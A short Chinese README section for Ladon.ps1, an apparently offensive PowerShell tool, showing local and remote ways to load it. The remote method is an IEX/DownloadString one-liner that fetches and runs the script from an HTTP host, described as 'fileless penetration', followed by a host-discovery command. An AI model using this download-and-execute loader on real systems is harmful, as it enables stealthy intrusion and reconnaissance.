### 运行环境
Ladon.ps1完美兼容win7-win10 PowerShell，不看版本可远程加载实现无文件渗透<br>

#### 0x001 PowerShell本地加载<br>
```bash
> powershell 
> Import-Module .\Ladon.ps1
> Ladon OnlinePC
```
<img src=https://k8gege.github.io/k8img/Ladon/PowerLadon.gif></img>

#### 0x002 Cmd本地加载
```bash
> powershell Import-Module .\Ladon.ps1;Ladon OnlinePC
```
<img src=https://k8gege.github.io/k8img/Ladon/ps/CmdPSLadon.gif></img>

#### 0x003 Cmd远程加载
```bash
> powershell "IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.5:800/Ladon.ps1'); Ladon OnlinePC"
```
<img src=https://k8gege.github.io/k8img/Ladon/ps/CmdPSRemoteLadon.gif></img>